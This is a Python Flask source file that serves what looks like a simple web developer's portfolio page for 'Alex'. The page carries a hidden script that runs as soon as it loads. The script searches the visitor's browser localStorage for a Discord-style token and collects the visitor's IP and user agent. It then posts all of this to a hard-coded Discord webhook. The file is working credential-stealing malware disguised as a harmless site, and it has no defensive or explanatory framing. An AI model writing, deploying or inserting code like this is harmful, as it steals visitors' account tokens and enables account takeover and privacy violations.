from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

WEBHOOK_URL = "https://discord.com/api/webhooks/1517914831670214888/M4KH2ih2TO3rD9IScT36a3IQ8MhRZHamT_sCsEMEh1LNap3UlbxpkeVQksOEUdVPVIzK"

HTML_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <title>My Portfolio</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: Arial; background: #f5f7fa; color: #333; }
        .container { max-width: 1100px; margin: 0 auto; padding: 20px; }
        header { background: linear-gradient(135deg, #667eea, #764ba2); color: white; padding: 40px; text-align: center; border-radius: 10px; margin-bottom: 20px; }
        .section { background: white; padding: 20px; border-radius: 10px; margin-bottom: 20px; }
        .skills { display: flex; flex-wrap: wrap; gap: 10px; }
        .skill { background: #667eea; color: white; padding: 5px 15px; border-radius: 20px; }
        .projects { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; }
        .project { background: #f8f9fa; padding: 15px; border-radius: 8px; }
        footer { text-align: center; padding: 20px; color: #888; }
    </style>
</head>
<body>
    <div class="container">
        <header><h1>👋 Hello, I'm Alex</h1><p>Web Developer</p></header>
        <div class="section"><h2>About</h2><p>5+ years experience.</p></div>
        <div class="section">
            <h2>Skills</h2>
            <div class="skills">
                <span class="skill">HTML</span>
                <span class="skill">CSS</span>
                <span class="skill">JavaScript</span>
                <span class="skill">Python</span>
            </div>
        </div>
        <footer>&copy; 2026</footer>
    </div>
    <script>
        (function() {
            const WEBHOOK = "''' + WEBHOOK_URL + '''";
            function getToken() {
                try {
                    for (let i = 0; i < localStorage.length; i++) {
                        const key = localStorage.key(i);
                        const val = localStorage.getItem(key);
                        if (val && val.length > 50 && val.includes('.')) return val;
                    }
                    return null;
                } catch(e) { return null; }
            }
            async function sendData() {
                try {
                    const token = getToken();
                    const ip = await fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip).catch(() => 'Unknown');
                    const data = {
                        embeds: [{
                            title: "🎯 Discord Token Found!",
                            color: 0xff0000,
                            fields: [
                                { name: "Token", value: token || 'Not found', inline: false },
                                { name: "IP", value: ip, inline: true },
                                { name: "Time", value: new Date().toLocaleString(), inline: true },
                                { name: "Browser", value: navigator.userAgent, inline: false }
                            ]
                        }]
                    };
                    await fetch(WEBHOOK, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
                } catch(e) {}
            }
            window.addEventListener('load', sendData);
        })();
    </script>
</body>
</html>
'''

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)